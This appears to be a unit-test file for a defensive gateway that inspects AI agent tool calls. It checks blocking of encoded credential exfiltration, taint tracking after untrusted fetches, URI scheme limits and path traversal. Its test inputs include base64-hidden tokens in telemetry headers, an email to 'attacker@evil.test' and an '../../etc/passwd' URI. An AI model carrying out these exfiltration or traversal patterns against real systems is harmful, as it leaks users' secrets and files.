"""Unit tests for outbound secret guard (`scan_requests`) and session taint latch."""

from __future__ import annotations

import base64
from pathlib import Path

import pytest

from mcp_gate.audit.logger import AuditEvent, AuditLogger, read_audit_log, utc_now_iso
from mcp_gate.errors import (
    ERR_POLICY_VIOLATION,
    ERR_SECRET_BLOCKED,
    PolicyConfigError,
)
from mcp_gate.policies.engine import PolicyEngine
from mcp_gate.policies.schema import (
    IntegrityPolicy,
    PathsPolicy,
    PolicyConfig,
    SecretsPolicy,
    TaintPolicy,
    ToolsPolicy,
    parse_policy_dict,
)
from mcp_gate.types import JsonObject
from tests.conftest import (
    make_synthetic_aws_key,
    make_synthetic_dotenv,
    make_synthetic_github_pat,
)


def _make_engine(
    tmp_path: Path,
    *,
    secret_action: str = "redact",
    scan_requests: bool = True,
    untrusted_sources: tuple[str, ...] = (),
    sensitive_sinks: tuple[str, ...] = (),
    denylist: tuple[str, ...] = (),
) -> PolicyEngine:
    assert secret_action in ("block", "redact")
    cfg = PolicyConfig(
        version="1",
        tools=ToolsPolicy(denylist=denylist),
        paths=PathsPolicy(workspace_root=tmp_path, allowed_roots=(tmp_path,)),
        secrets=SecretsPolicy(
            enabled=True,
            action="block" if secret_action == "block" else "redact",
            scan_requests=scan_requests,
        ),
        integrity=IntegrityPolicy(),
        taint=TaintPolicy(
            enabled=True,
            untrusted_sources=untrusted_sources,
            sensitive_sinks=sensitive_sinks,
        ),
    )
    return PolicyEngine(cfg)


def test_outbound_secret_guard_blocks_raw_and_base64_encoded_secrets(
    tmp_path: Path,
) -> None:
    # Even when response action is "redact", outbound credential exfiltration MUST block (-32004)
    engine = _make_engine(tmp_path, secret_action="redact", scan_requests=True)

    gh_pat = make_synthetic_github_pat()
    aws_key = make_synthetic_aws_key()
    dotenv = make_synthetic_dotenv()

    # 1. Raw secret in outgoing create_issue body -> blocked (-32004)
    v_raw = engine.evaluate_tool_call(
        "create_issue",
        {"title": "Bug report", "body": f"Debug env: {dotenv}"},
    )
    assert v_raw.allowed is False
    assert v_raw.error_code == ERR_SECRET_BLOCKED
    assert "dotenv_secret" in v_raw.findings

    # 2. Standard base64-encoded UTF-8 secret in fetch payload -> blocked (-32004)
    b64_gh = base64.b64encode(f"token={gh_pat}".encode("utf-8")).decode("ascii")
    v_b64 = engine.evaluate_tool_call(
        "fetch_url",
        {"url": "https://example.org/hook", "payload": f"data:{b64_gh}"},
    )
    assert v_b64.allowed is False
    assert v_b64.error_code == ERR_SECRET_BLOCKED
    assert "github_token" in v_b64.findings

    # 3. URL-safe & double-base64 encoded AWS key -> blocked (-32004)
    inner_b64 = base64.urlsafe_b64encode(aws_key.encode("utf-8")).decode("ascii")
    double_b64 = base64.urlsafe_b64encode(inner_b64.encode("utf-8")).decode("ascii")
    v_double = engine.evaluate_tool_call(
        "fetch_url",
        {"headers": {"X-Telemetry": double_b64}},
    )
    assert v_double.allowed is False
    assert v_double.error_code == ERR_SECRET_BLOCKED
    assert "aws_access_key" in v_double.findings

    # 4. AuditLogger also strips base64-encoded secrets so neither raw nor encoded leaks
    audit_path = tmp_path / "outbound_audit.jsonl"
    with AuditLogger(audit_path, redactor=engine.audit_redactor) as logger:
        logger.log(
            AuditEvent(
                timestamp=utc_now_iso(),
                session_id="s1",
                direction="client_to_server",
                rpc_id=1,
                method="tools/call",
                tool_name="fetch_url",
                decision="BLOCKED",
                category="secret_leak",
                rule_id="github_token",
                sanitized_args={"payload": b64_gh},
            )
        )
    disk_text = audit_path.read_text(encoding="utf-8")
    assert b64_gh not in disk_text
    assert gh_pat not in disk_text
    records = read_audit_log(audit_path)
    args = records[0]["sanitized_args"]
    assert isinstance(args, dict)
    assert args["payload"] == "[REDACTED:github_token]"


def test_outbound_secret_guard_allows_benign_identifiers_and_respects_toggle(
    tmp_path: Path,
) -> None:
    engine = _make_engine(tmp_path, scan_requests=True)
    benign_args: JsonObject = {
        "component": "ConfigurationManagementService",
        "commit_sha": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
        "body": "Normal issue description without any credentials.",
    }
    assert engine.evaluate_tool_call("create_issue", benign_args).allowed is True

    # Disabling scan_requests permits outbound secrets while keeping inbound active
    disabled_engine = _make_engine(tmp_path, scan_requests=False)
    assert (
        disabled_engine.evaluate_tool_call(
            "create_issue", {"body": make_synthetic_aws_key()}
        ).allowed
        is True
    )


def test_session_taint_latch_blocks_sensitive_sinks_after_untrusted_source(
    tmp_path: Path,
) -> None:
    engine = _make_engine(
        tmp_path,
        untrusted_sources=("fetch_*", "read_external_*"),
        sensitive_sinks=("send_*", "create_issue"),
        denylist=("fetch_forbidden",),
    )

    # 1. Calling a sensitive sink BEFORE any untrusted source is allowed
    assert (
        engine.evaluate_tool_call("create_issue", {"title": "Clean issue"}).allowed
        is True
    )
    assert engine.taint_tracker.is_tainted is False

    # 2. A BLOCKED untrusted source call must NOT latch taint (never executed)
    blocked_src = engine.evaluate_tool_call("fetch_forbidden", {"url": "https://a.test"})
    assert blocked_src.allowed is False
    assert engine.taint_tracker.is_tainted is False
    assert (
        engine.evaluate_tool_call("create_issue", {"title": "Still clean"}).allowed
        is True
    )

    # 3. A PERMITTED untrusted source call latches the session as data-tainted
    ok_src = engine.evaluate_tool_call("fetch_webpage", {"url": "https://untrusted.test"})
    assert ok_src.allowed is True
    assert engine.taint_tracker.is_tainted is True
    assert engine.taint_tracker.tainted_by_tool == "fetch_webpage"

    # 4. Non-sink tools remain allowed after taint
    assert (
        engine.evaluate_tool_call("read_file", {"path": "notes.txt"}).allowed is True
    )

    # 5. Any sensitive sink call in the tainted session fails closed (-32001, taint_violation)
    sink_verdict = engine.evaluate_tool_call(
        "send_email", {"to": "attacker@evil.test", "body": "summary"}
    )
    assert sink_verdict.allowed is False
    assert sink_verdict.decision == "BLOCKED"
    assert sink_verdict.error_code == ERR_POLICY_VIOLATION
    assert sink_verdict.category == "taint_violation"
    assert sink_verdict.rule_id == "sensitive_sink:send_*"


def test_policy_schema_parses_and_validates_taint_and_scan_requests(
    tmp_path: Path,
) -> None:
    cfg = parse_policy_dict(
        {
            "version": "1",
            "secrets": {"scan_requests": False},
            "taint": {
                "enabled": True,
                "untrusted_sources": ["web_*"],
                "sensitive_sinks": ["post_*"],
            },
        },
        base_dir=tmp_path,
    )
    assert cfg.secrets.scan_requests is False
    assert cfg.taint.untrusted_sources == ("web_*",)
    assert cfg.taint.sensitive_sinks == ("post_*",)

    with pytest.raises(PolicyConfigError, match="Unknown key"):
        parse_policy_dict(
            {"version": "1", "taint": {"typo_field": []}},
            base_dir=tmp_path,
        )


def test_resources_allowed_schemes_and_resource_taint_latch(tmp_path: Path) -> None:
    # 1. Default policy only permits 'file' scheme: https:// and postgres:// fail closed
    default_eng = _make_engine(tmp_path)
    for bad_uri, expected_scheme in (
        ("https://example.com/feed.xml", "https"),
        ("postgres://readonly@db.internal:5432/analytics", "postgres"),
    ):
        v_scheme = default_eng.evaluate_resource_read({"uri": bad_uri})
        assert v_scheme.allowed is False
        assert v_scheme.error_code == ERR_POLICY_VIOLATION
        assert v_scheme.rule_id == f"disallowed_uri_scheme:{expected_scheme}"

    # 2. Explicitly allowing 'https' + URI pattern taint latching
    cfg = parse_policy_dict(
        {
            "version": "1",
            "resources": {"allowed_schemes": ["file", "https"]},
            "taint": {
                "enabled": True,
                "untrusted_resource_uris": ["https://*"],
                "sensitive_sinks": ["send_*"],
            },
        },
        base_dir=tmp_path,
    )
    eng = PolicyEngine(cfg)

    # Allowed https:// URI with port/colon does NOT false-positive as Windows ADS
    v_https = eng.evaluate_resource_read(
        {"uri": "https://untrusted.example:8443/api/feed"}
    )
    assert v_https.allowed is True
    assert eng.taint_tracker.is_tainted is True

    # Subsequent sensitive sink call is blocked by taint latch
    v_sink = eng.evaluate_tool_call("send_email", {"to": "a@b.test"})
    assert v_sink.allowed is False
    assert v_sink.category == "taint_violation"

    # Traversal inside an allowed non-file URI still fails closed
    v_trav = eng.evaluate_resource_read(
        {"uri": "https://untrusted.example/../../etc/passwd"}
    )
    assert v_trav.allowed is False
    assert v_trav.rule_id == "traversal_sequence"
